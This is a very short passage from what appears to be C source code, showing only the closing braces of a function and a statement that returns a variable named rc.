    }
    return rc;
}
